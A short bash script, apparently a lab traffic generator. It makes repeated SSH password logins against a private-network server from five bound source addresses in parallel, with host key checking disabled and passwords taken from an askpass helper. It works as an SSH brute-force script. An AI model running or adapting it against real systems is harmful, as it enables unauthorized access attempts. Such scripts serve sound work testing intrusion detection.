#!/bin/bash
SERVER=10.0.151.20
O="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=5"
export SSH_ASKPASS=/tmp/askpass.sh SSH_ASKPASS_REQUIRE=force
attack() {
  for i in $(seq 1 9); do
    ssh -b "$1" $O ubuntu@$SERVER true </dev/null 2>/dev/null
    sleep 8
  done
}
echo "START $(date +%s) $(date)"
for ip in 10.0.151.160 10.0.151.161 10.0.151.162 10.0.151.163 10.0.151.164; do
  attack $ip &
done
wait
echo "END $(date +%s) $(date)"
